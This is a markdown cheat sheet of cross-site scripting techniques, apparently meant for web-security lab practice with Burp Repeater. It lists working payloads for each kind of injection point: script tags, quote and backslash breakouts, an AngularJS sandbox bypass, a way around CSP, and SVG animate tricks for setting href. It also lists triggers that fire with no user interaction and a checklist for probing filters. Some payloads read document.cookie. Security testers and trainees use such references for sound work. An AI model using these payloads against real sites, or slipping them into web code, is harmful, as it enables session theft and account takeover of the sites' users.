# XSS Sink Reference Table

Quick lookup: identify the sink, pick the matching technique.

| Sink | Identify it by | Technique |
|---|---|---|
| HTML body, unescaped | Payload appears directly in page HTML | `<script>alert(1)</script>` or any tag |
| HTML body, angle brackets encoded | `<`/`>` come back as `&lt;`/`&gt;` | Nothing fires without a tag — check for an attribute/JS sink instead |
| Attribute value, quotes encoded, angle brackets encoded | Reflection sits inside `attr="..."` | Break out with the quote the template *actually* uses (check single vs. double), add a new attribute+event handler |
| Fully-controlled attribute (whole value is the field) | No fixed text around your input in the attribute | Just submit the full payload as the value — e.g. `javascript:alert(1)` — no breakout needed |
| `innerHTML` | DOM built via `.innerHTML = ...` | Event-handler tags work (`<img src=x onerror=...>`); `<script>` tags never execute via innerHTML |
| `document.write` | Sink is literally `document.write(...)` | Same as HTML body — tags/event-handlers both work |
| jQuery `$(...)` selector | String starting with `<` passed to `$()` | Treated as HTML, not a CSS selector — same event-handler-tag technique |
| JS string literal (`var x = '...'`) | Payload sits inside a `<script>` block's quoted string | Close the quote, write a real statement, comment out the rest: `';alert(1)//` |
| JS string, quote+backslash escaped | Filter turns `'`→`\'`, `\\'`→`\\\\\\'` | Try `</script><script>...` tag-close trick first if angle brackets are untouched |
| JS string, only quote escaped (backslash untouched) | `\'` input comes back as `\\\\'` | Leading backslash + quote: `\'-alert(1)//` |
| JS template literal (backtick string) | Sink wraps input in `` `...` `` | `${...}` substitution runs as code with no breakout needed |
| JSON-in-script (object/array literal in a `<script>` block) | Reflected value sits inside `{...}` or `[...]` in a script | `\"-alert(1)}//` — escape string, run code, close the object, comment the rest |
| `<select>`/`<option>` | Payload nested inside a dropdown | Browser treats contents as plain text — close with `</option></select>` before any new tag |
| AngularJS `{{ }}` | Element has `ng-app`, your input in `{{ }}` | `{{constructor.constructor('alert(1)')()}}` (sandbox bypass) |
| CSP-restricted, framework already loaded | `eval`/inline `<script>` blocked but a framework's own expression grammar is available | Use the framework's own assignment/invocation syntax (e.g. AngularJS `(z=alert)(document.cookie)`) instead of `eval`/`Function()` |
| `href`/`src` attribute | Click-triggered navigation, `javascript:` URI possible | `javascript:alert(document.cookie)` |
| `href` blocked as a static attribute | Filter inspects only submitted markup | SVG `<animate attributeName="href" values="javascript:...">` sets it dynamically at runtime |
| Event handlers AND `href` both blocked | No static trigger available at all | Same `<animate>` trick — the attribute only exists after the animation starts |

## Trigger reference (when the payload needs to fire with zero interaction)

| Trigger | When to use |
|---|---|
| `onload` | Element/page load — most reliable default |
| `onerror` (on `<img src=x>`) | Forces a guaranteed failed resource load |
| `autofocus` + `onfocus` + `tabindex` | Custom/non-standard tags with no native focus behavior |
| URL fragment matching an element's `id` | Auto-focuses that element on page load — no click, no `autofocus` attribute needed |
| Forced `onresize` (`<body onresize=...>` + iframe `onload` shrinking its width) | When all the usual tags/attributes are blocked but `<body>`+`onresize` isn't |
| `hashchange` event (via exploit-server iframe changing its own `src` hash after load) | Sinks that only react to a hash *changing*, not the hash the page loaded with |
| `accesskey` + `onclick` | Non-interactive elements (e.g. `<link>`) — Chrome-only trigger |

## Filter-probing checklist (run before picking a technique)

In Burp Repeater, send each of these **one at a time** and read the raw response body:

- `<` and `>` — stripped? HTML-entity encoded? passed through?
- `'` and `"` — stripped? backslash-escaped? HTML-entity encoded? passed through?
- `` ` `` — same as above (matters for template-literal sinks)
- `\` — is it escaped itself, or does it pass through untouched (which can combine with the filter's *own* inserted backslash)?
- `(` and `)` — some filters strip these outright (rules out `alert()`-style calls — use a tagged template literal instead, e.g. `` alert`1` ``)
